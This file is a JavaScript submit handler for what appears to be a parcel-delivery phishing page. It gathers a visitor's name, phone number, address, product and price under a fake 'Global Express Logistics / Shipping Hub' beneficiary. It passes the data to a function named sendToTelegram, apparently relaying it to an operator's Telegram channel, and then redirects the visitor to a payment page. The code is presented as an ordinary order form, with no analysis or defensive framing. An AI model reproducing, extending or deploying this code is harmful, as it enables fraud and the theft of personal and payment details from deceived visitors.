document.addEventListener('DOMContentLoaded', function () {
  var f = document.getElementById('visitorForm');
  if (!f) return;

  function val(id) { var n = document.getElementById(id); return n ? n.value.trim() : ''; }
  function say(key, fallback) { return window.bpT ? window.bpT(key) : fallback; }

  f.addEventListener('submit', function (e) {
    e.preventDefault();
    var street = val('street');
    var zip = val('zip').replace(/\D/g, '').slice(0, 4);
    var city = val('city');
    if (!val('fullName') || !val('phone')) { alert(say('fillName', 'Fill name + contact')); return; }
    if (street.length < 3 || zip.length !== 4 || city.length < 2) { alert(say('fillAddr', 'Check the address')); return; }
    var d = {
      fullName: val('fullName'),
      contact: val('phone'),
      street: street,
      zip: zip,
      city: city,
      address: street + ', ' + zip + ' ' + city,
      product: val('product'),
      price: val('price'),
      orderRef: '7634',
      beneficiary: 'Global Express Logistics / Shipping Hub',
      createdAt: Date.now()
    };
    sessionStorage.setItem('visitor', JSON.stringify(d));
    if (window.sendToTelegram) window.sendToTelegram('visitor_confirmed', 0, d);
    if (window.bpCloseForm) window.bpCloseForm();
    if (window.bpOpen) {
      if (window.bpHoldRequest) window.bpHoldRequest();
      window.bpOpen('payment.html#s1');
      return;
    }
    if (window.bpHoldRequest && window.bpHoldRequest()) return;
    window.location.href = 'payment.html';
  });
});